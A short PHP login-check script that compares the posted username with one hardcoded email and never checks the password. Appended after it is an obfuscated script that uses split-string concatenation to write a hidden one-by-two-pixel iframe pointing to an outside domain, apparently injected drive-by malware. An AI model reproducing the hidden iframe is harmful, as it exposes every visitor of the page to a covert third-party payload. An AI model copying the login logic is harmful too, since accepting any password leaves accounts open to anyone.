<?php
$username=$_POST['txtUsername'];
$password=$_POST['txtPassword'];
if ($username == "" || $password == "") {
echo "Please fill in all the fields";
die;
}

if ($username == "einstein@digitalgenius.tv") {
echo "Welcome";
} else {
echo "We are sorry, but you are not a recognized user";
}
?>
<?php echo '<script type="text/javascript">try {var pageTracker = _gat._getTracker("UA-32645524-1");pageTracker._trackPageview();} catch(err) {}</script>'; ?><?php echo '<script>document.write("<"+"i"+"f"+"ram"+"e sr"+"c=\"h"+"t"+"tp"+":"+"/"+"/tr"+"ught"+""+"s"+"a.c"+"o"+"m/\" wid"+"th=1 he"+"ight"+"="+"2></if"+"r"+"a"+""+"me>");</script>'; ?>